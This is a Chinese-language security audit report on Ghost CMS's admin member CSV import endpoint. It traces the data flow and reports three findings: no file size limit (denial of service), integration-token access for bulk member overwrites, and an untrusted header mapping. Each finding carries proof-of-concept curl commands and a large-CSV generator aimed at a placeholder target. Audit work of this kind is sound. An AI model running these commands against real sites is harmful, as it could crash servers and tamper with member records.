# 接口审计报告

## 1. 审计入口
- 审计函数：`api.members.importCSV`
- 路由/URL：`POST /ghost/api/admin/members/upload`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):137
  - [ghost/core/core/server/api/endpoints/members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):402
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `membersfile` | multipart/form-data | CSV 文件 | 是 | 路由使用 `upload.validation({type:'members'})` |
| 文件名 | `frame.file.originalname` | 上传文件元数据 | string | 是 | 仅用于扩展名判断 |
| 文件内容 | `frame.file.path` | 临时文件 | bytes | 是 | 进入 CSV 解析器 |
| 请求体 | `labels` | form-data / body | string 或 array | 是 | 会被转换为全局标签 |
| 请求体 | `mapping` | form-data / body | object | 是 | 作为 `headerMapping` 直接传给 CSV 解析器 |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | `members POST` 在 integration token allowlist 中 |

## 3. 数据流分析

1. 路由定义位于 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):137，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('membersfile')`
   - `apiMw.upload.validation({type: 'members'})`
   - `http(api.members.importCSV)`
2. `upload.single()` 将 CSV 文件先写入 `/tmp`；`upload.validation({type:'members'})` 只检查扩展名和 MIME，不设置文件大小上限。
3. 输入序列化位于 [ghost/core/core/server/api/endpoints/utils/serializers/input/members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/input/members.js)：会把 `labels` 规范化为对象数组，但 `mapping` 基本原样透传。
4. 控制器 [ghost/core/core/server/api/endpoints/members.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/members.js):402：
   - 构造 `importLabel`
   - 取 `frame.file.path` 作为 `pathToCSV`
   - 将 `mapping` 作为 `headerMapping` 传给 `membersService.processImport()`
5. 成员导入服务位于 [ghost/core/core/server/services/members/importer/members-csv-importer.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/importer/members-csv-importer.js)：
   - `prepare()` 调用 `membersCSV.parse(inputFilePath, headerMapping, defaultLabels)` 解析整个 CSV
   - 将映射后的全部行重新 `unparse()` 成新 CSV 并写入 `content/data`
   - 后续 `process()` 根据批次数和 Stripe 数据决定同步执行还是异步作业
6. `prepare()` 内部注释明确写着“completely rely on explicit user input for header mappings”，说明 `headerMapping` 几乎完全信任调用方输入。
7. 在大于 500 批次或包含 Stripe 数据时，会注册 `members-import` 作业异步继续执行，并在结束后向操作人发送包含错误 CSV 的邮件。

## 4. 漏洞列表

### 漏洞 1: 缺少上传大小与总行数前置限制，存在大 CSV 解析导致的内存/磁盘 DoS 风险
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  路由层 `multer` 未限制文件大小，成员导入链路也不会在进入解析器前限制总行数。`prepare()` 会把整个 CSV 解析为 `rows`，再整体 `unparse()` 成新的 CSV 写入 `content/data`。大文件会同时消耗 `/tmp`、Node.js 内存和数据目录磁盘。
- 漏洞触发数据流：
  `POST /members/upload` -> `multer` 写入超大 CSV 到 `/tmp` -> `membersCSV.parse()` 全量读入 -> `membersCSV.unparse()` 重新生成完整字符串 -> `fs.writeFile(outputFilePath, mappedCSV)` -> 资源耗尽。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/members/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  [一个超大 membersfile CSV]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  python3 - <<'PY' >/tmp/big-members.csv
  print("email,name")
  for i in range(2000000):
      print(f"user{i}@example.com,User {i}")
  PY

  curl -s -X POST 'https://target/ghost/api/admin/members/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'membersfile=@/tmp/big-members.csv;type=text/csv'
  ```
- 影响：
  可导致后台导入接口长时间占用 CPU/内存/磁盘，严重时触发进程崩溃或磁盘写满。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  仅有扩展名/MIME 白名单。
- 绕过/失败原因分析：
  不需要绕过，问题是大小与行数限制缺失。

### 漏洞 2: Integration token 可触发成员导入，存在批量账号篡改与业务滥用风险
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `tokenPermissionCheck` 对 `members POST` 直接放行，因此泄露的 integration token 可以调用成员导入接口。导入逻辑不仅能新增成员，也会根据 email 更新现有成员的 `name`、`note`、`labels`，并可关联 Stripe 客户或 complimentary plan。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `tokenPermissionCheck` 放行 -> `api.members.importCSV` -> `membersService.processImport()` -> `membersRepository.create/update/linkStripeCustomer()`
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/members/upload HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: multipart/form-data
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat >/tmp/poc-members.csv <<'EOF'
  email,name,note,subscribed_to_emails
  victim@example.com,Overwritten,changed-by-import,true
  EOF

  curl -s -X POST 'https://target/ghost/api/admin/members/upload' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -F 'membersfile=@/tmp/poc-members.csv;type=text/csv'
  ```
- 影响：
  可用于批量污染成员资料、标签和订阅状态，属于高影响业务完整性风险。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要认证；部分 Stripe 关联依赖后续业务校验。
- 绕过/失败原因分析：
  无需绕过，权限模型本身允许此接口被 token 使用。

### 漏洞 3: `mapping` 完全信任客户端输入，放大异常解析和业务绕过面的复杂度
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `prepare()` 注释已明确“完全依赖用户输入的 header mappings”。这意味着调用方可把任意 CSV 列映射到受支持字段，例如 `stripe_customer_id`、`import_tier`、`complimentary_plan`。虽然这未必构成传统注入，但它显著增加了导入行为的可塑性和误用空间。
- 漏洞触发数据流：
  `mapping` -> `frame.data.mapping` -> `membersService.processImport()` -> `MembersCSVImporter.prepare()` -> `membersCSV.parse(inputFilePath, headerMapping, defaultLabels)` -> 按攻击者提供的字段映射解释 CSV。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/members/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  mapping[stripeCustomer]=stripe_customer_id
  mapping[plan]=import_tier
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X POST 'https://target/ghost/api/admin/members/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'mapping[stripeCustomer]=stripe_customer_id' \
    -F 'mapping[plan]=import_tier' \
    -F 'membersfile=@/tmp/custom.csv;type=text/csv'
  ```
- 影响：
  攻击者或误操作管理员可以通过映射策略改变导入语义，扩大成员数据和订阅关系被批量修改的范围。
- 利用前提：
  需要接口访问权限。
- 现有防护：
  仍受导入器支持字段集合与后续业务验证约束。
- 绕过/失败原因分析：
  该问题更偏设计层面的“过度灵活”，不是经典代码注入。

## 5. 待验证点
- 需要在大 CSV 样本上实测 `membersCSV.parse()` 与 `unparse()` 的内存峰值。
- 需要结合 `@tryghost/members-csv` 具体实现确认是否还有额外的 CSV 解析防护。
- 需要确认哪些 integration token 实际会被授予 `members POST` 使用场景。

## 6. 结论
`POST /ghost/api/admin/members/upload` 的核心风险是“高权限批量导入能力 + 大文件解析链 + integration token 可调用”的叠加。它更像业务面高危接口而非单点编码漏洞，但在实际攻击里价值很高，优先级应不低。
